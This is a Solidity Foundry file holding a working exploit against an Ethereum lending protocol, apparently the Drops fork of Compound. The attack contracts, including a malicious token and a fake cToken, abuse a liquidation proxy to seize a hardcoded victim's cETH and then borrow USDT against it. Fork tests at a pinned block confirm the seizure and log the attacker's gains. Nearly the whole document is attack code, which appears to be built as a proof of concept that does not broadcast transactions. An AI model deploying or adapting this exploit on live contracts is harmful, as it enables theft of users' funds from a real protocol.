// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20T71 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external;
    function approve(address, uint256) external;
    function transferFrom(address, address, uint256) external;
}
interface ICEtherT71 {
    function balanceOf(address) external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
    function getCash() external view returns (uint256);
    function mint() external payable;
    function redeem(uint256) external returns (uint256);
    function borrowBalanceStored(address) external view returns (uint256);
    function liquidateBorrow(address, address) external payable;
}
interface IProxyT71 {
    function liquidateWithSingleRepay(address payable, address, address, uint256) external payable;
    function extraRepayAmount() external view returns (uint256);
}
interface IMalCTokT71 {
    function balanceOf(address) external view returns (uint256);
}

contract DropsAttackRunnerT71 {
    address constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;
    address constant PROXY = 0x11FF91f17E43C2C5C241850d261CaE5Febb9B439;
    address constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address constant D1_USDC = 0x7489c6BaAba57d9a431642b26E034aCD191039f7;
    address constant D1_USDT = 0xb4F88dc4783D7395bBC1B8cE64C66580Cde3c13A;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
    address constant COMP = 0xB70FB69a522ed8D4613C4C720F91F93a836EE2f5;
    address public immutable owner;
    MalTok public immutable malToken;
    MalCTok public immutable malCToken;
    uint256 public seized;

    constructor(address _owner, uint256 borrowAmount) payable {
        require(msg.value == 1 wei, "seed");
        owner = _owner;
        malToken = new MalTok();
        malCToken = new MalCTok{value: 1 wei}(address(malToken), address(this));
        uint256 targetSeize = ICEtherT71(D1_ETH).balanceOf(VICTIM);
        uint256 er = ICEtherT71(D1_ETH).exchangeRateStored();
        uint256 totalRepay = (targetSeize * er) / 1e18;
        require(targetSeize > 0 && totalRepay > 1, "state");
        uint256 extra = totalRepay - 1;
        IProxyT71(PROXY).liquidateWithSingleRepay(payable(VICTIM), D1_USDC, address(malCToken), extra);
        seized = ICEtherT71(D1_ETH).balanceOf(address(malCToken));
        require(seized > (targetSeize * 9) / 10, "seize");
        if (borrowAmount > 0) {
            malCToken.borrowUsdt(D1_USDT, USDT, borrowAmount);
            IERC20T71(USDT).transfer(_owner, IERC20T71(USDT).balanceOf(address(this)));
        }
    }
    receive() external payable {}

    function redeemAndSweep(uint256 repayAmt) external {
        require(msg.sender == owner, "owner");
        if (repayAmt > 0) {
            IERC20T71(USDT).transferFrom(msg.sender, address(this), repayAmt);
            IERC20T71(USDT).approve(address(malCToken), repayAmt);
        }
        malCToken.redeemAndSweep(D1_USDT, USDT, repayAmt);
        (bool ok,) = owner.call{value: address(this).balance}("");
        require(ok, "eth");
    }
}

contract MalTok {
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
}

contract MalCTok {
    address constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;
    address constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address constant COMP = 0xB70FB69a522ed8D4613C4C720F91F93a836EE2f5;
    address public immutable malToken;
    address public immutable owner;
    constructor(address t, address o) payable { malToken = t; owner = o; }
    receive() external payable {}
    function borrowBalanceCurrent(address) external pure returns (uint256) { return 0; }
    function underlying() external view returns (address) { return malToken; }
    function liquidateBorrow(address, uint256, address) external payable returns (uint256) {
        ICEtherT71(D1_ETH).liquidateBorrow{value: 1 wei}(VICTIM, D1_ETH);
        return 0;
    }
    function mint(uint256) external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function borrowUsdt(address cUsdt, address usdt, uint256 amount) external {
        address[] memory mk = new address[](1); mk[0] = D1_ETH;
        uint256[] memory errs = IComp(COMP).enterMarkets(mk);
        require(errs[0] == 0, "enter");
        uint256 err = ICErc20(cUsdt).borrow(amount);
        require(err == 0, "borrow");
        IERC20T71(usdt).transfer(msg.sender, IERC20T71(usdt).balanceOf(address(this)));
    }
    function redeemAndSweep(address cUsdt, address usdt, uint256 repayAmt) external {
        require(msg.sender == owner, "owner");
        if (repayAmt > 0) {
            IERC20T71(usdt).transferFrom(msg.sender, address(this), repayAmt);
            IERC20T71(usdt).approve(cUsdt, repayAmt);
            require(ICErc20(cUsdt).repayBorrow(repayAmt) == 0, "repay");
        }
        uint256 bal = ICEtherT71(D1_ETH).balanceOf(address(this));
        require(bal > 0, "bal");
        require(ICEtherT71(D1_ETH).redeem(bal) == 0, "redeem");
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "eth");
    }
}
interface IComp { function enterMarkets(address[] calldata) external returns (uint256[] memory); }
interface ICErc20 { function borrow(uint256) external returns (uint256); function repayBorrow(uint256) external returns (uint256); }

/// @notice Fork verification at pinned Ethereum block 26682631. No broadcast; uses synthetic
/// test balances. Includes independent negative controls for immediate redeem and self-supply.
contract Ex71ForkTest is Test {
    address constant PROXY = 0x11FF91f17E43C2C5C241850d261CaE5Febb9B439;
    address constant D1_ETH = 0xD72929e284E8bc2f7458A6302bE961B91bccB339;
    address constant VICTIM = 0xAc9d7336eC3DF01596bD3bF20Ff53ACc66bb4761;
    address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;

    receive() external payable {}

    function _fork() internal {
        vm.createSelectFork(
            vm.envOr("FORK_URL", string("https://ethereum-rpc.publicnode.com")),
            vm.envOr("FORK_BLOCK", uint256(26682631))
        );
        require(block.chainid == 1, "chain");
    }

    function testExploitSeizesAndBorrowsUsdt() public {
        _fork();
        uint256 victimBefore = ICEtherT71(D1_ETH).balanceOf(VICTIM);
        uint256 er = ICEtherT71(D1_ETH).exchangeRateStored();
        uint256 cashBefore = ICEtherT71(D1_ETH).getCash();
        uint256 usdtBefore = IERC20T71(USDT).balanceOf(address(this));
        uint256 ethBefore = address(this).balance;
        require(ethBefore >= 1 wei, "eth");
        uint256 g0 = gasleft();
        DropsAttackRunnerT71 runner = new DropsAttackRunnerT71{value: 1 wei}(address(this), 1_000_000);
        uint256 gasUsedMeasure = g0 - gasleft();
        uint256 seized = ICEtherT71(D1_ETH).balanceOf(address(runner.malCToken()));
        uint256 claimValue = (seized * er) / 1e18;
        uint256 usdtAfter = IERC20T71(USDT).balanceOf(address(this));
        console2.log("EX71 fork block", block.number);
        console2.log("EX71 victim cETH before", victimBefore);
        console2.log("EX71 victim cETH after", ICEtherT71(D1_ETH).balanceOf(VICTIM));
        console2.log("EX71 attacker seized cETH", seized);
        console2.log("EX71 seized claim ETH wei", claimValue);
        console2.log("EX71 D1-ETH cash before", cashBefore);
        console2.log("EX71 D1-ETH cash after", ICEtherT71(D1_ETH).getCash());
        console2.log("EX71 USDT received units", usdtAfter - usdtBefore);
        console2.log("EX71 measured gas (test frame)", gasUsedMeasure);
        console2.log("EX71 extraRepayAmount after", IProxyT71(PROXY).extraRepayAmount());
        require(seized > (victimBefore * 9) / 10, "seized <90%");
        require(usdtAfter - usdtBefore == 1_000_000, "usdt");
        require(address(this).balance == ethBefore - 1 wei, "unexpected ETH");
        require(IProxyT71(PROXY).extraRepayAmount() == 0, "extra repay not cleared");

        // Negative control 1: seized cETH cannot be redeemed at live D1-ETH cash (8 wei) and is
        // additionally locked by the 1 USDT borrow debt taken against it (redeem error 3).
        vm.prank(address(runner.malCToken()));
        uint256 err = ICEtherT71(D1_ETH).redeem(seized);
        console2.log("EX71 redeem error code with 1 USDT debt", err);
        require(err != 0, "redeem unexpectedly succeeded");
    }

    function testNegativeRedeemCashInsufficientNoBorrow() public {
        _fork();
        uint256 victimBefore = ICEtherT71(D1_ETH).balanceOf(VICTIM);
        DropsAttackRunnerT71 runner = new DropsAttackRunnerT71{value: 1 wei}(address(this), 0);
        uint256 seized = ICEtherT71(D1_ETH).balanceOf(address(runner.malCToken()));
        require(seized > (victimBefore * 9) / 10, "seized <90%");
        vm.prank(address(runner.malCToken()));
        uint256 err = ICEtherT71(D1_ETH).redeem(seized);
        console2.log("EX71 redeem error code no debt (cash 8 wei)", err);
        require(err == 14, "expected TOKEN_INSUFFICIENT_CASH (14)");
    }

    function testNegativeSelfSupplyIsCircular() public {
        _fork();
        vm.deal(address(this), 1 ether);
        uint256 startEth = address(this).balance;
        uint256 er = ICEtherT71(D1_ETH).exchangeRateStored();
        ICEtherT71(D1_ETH).mint{value: 0.2 ether}();
        uint256 mintedCeth = ICEtherT71(D1_ETH).balanceOf(address(this));
        DropsAttackRunnerT71 runner = new DropsAttackRunnerT71{value: 1 wei}(address(this), 0);
        // Realize seized cETH against the 0.2 ETH we ourselves supplied.
        runner.redeemAndSweep(0);
        // Redeem our own minted cETH for the remaining cash (cannot exceed cash).
        uint256 cashNow = ICEtherT71(D1_ETH).getCash();
        uint256 tokensToRedeem = (cashNow * 1e18) / er;
        if (tokensToRedeem > mintedCeth) tokensToRedeem = mintedCeth;
        uint256 rerr = ICEtherT71(D1_ETH).redeem(tokensToRedeem);
        require(rerr == 0, "own redeem failed");
        uint256 endEth = address(this).balance;
        int256 netEth = int256(endEth) - int256(startEth);
        console2.log("EX71 self-supply deposited wei", uint256(0.2 ether));
        console2.log("EX71 self-supply minted cETH", mintedCeth);
        console2.log("EX71 self-supply seized cETH", runner.seized());
        console2.log("EX71 self-supply final ETH delta wei", netEth);
        require(netEth <= 0, "self-supply unexpectedly profitable");
    }
}
